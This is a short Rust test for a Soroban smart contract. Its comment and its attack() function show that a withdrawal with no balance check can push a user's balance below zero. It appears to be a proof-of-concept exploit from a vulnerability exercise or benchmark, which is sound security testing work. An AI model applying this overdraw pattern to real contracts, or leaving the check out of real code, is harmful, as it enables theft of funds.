// Nothing checks the balance before the debit, so it goes below zero.

use super::*;
use soroban_sdk::testutils::Address as _;

pub fn attack() -> bool {
    let env = Env::default();
    let user = Address::generate(&env);
    let client = BankClient::new(&env, &env.register(Bank, (user.clone(), 100i128)));
    env.mock_all_auths();
    client.withdraw(&user, &100);

    let _ = client.try_withdraw(&user, &1_000);
    client.balance(&user) < 0
}
